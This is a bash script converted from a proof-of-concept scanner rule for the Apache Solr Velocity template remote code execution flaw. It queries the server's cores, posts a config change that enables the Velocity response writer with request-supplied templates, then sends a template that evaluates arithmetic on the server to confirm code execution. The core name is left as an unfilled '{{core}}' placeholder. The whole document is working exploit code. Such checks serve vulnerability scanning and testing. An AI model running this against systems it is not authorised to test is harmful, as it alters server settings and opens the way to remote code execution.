#!/bin/bash
# Converted from pocs\solr-velocity-template-rce.yml

r1=$(( $RANDOM % (40000 - 20000) + 20000 ))
r2=$(( $RANDOM % (40000 - 20000) + 20000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/solr/admin/cores?wt=json"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/solr/{{core}}/config" "Content-Type:application/json" "{
  \"update-queryresponsewriter\": {
    \"startup\": \"test\",
    \"name\": \"velocity\",
    \"class\": \"solr.VelocityResponseWriter\",
    \"template.base.dir\": \"\",
    \"solr.resource.loader.enabled\": \"true\",
    \"params.resource.loader.enabled\": \"true\"
  }
}"

echo "Using ./bin/httpie.exe to run rule r2..."
./bin/httpie.exe GET "$1/solr/{{core}}/select?q=1&&wt=velocity&v.template=custom&v.template.custom=%23set(%24c%3D$r1%20*%20$r2)%24c"
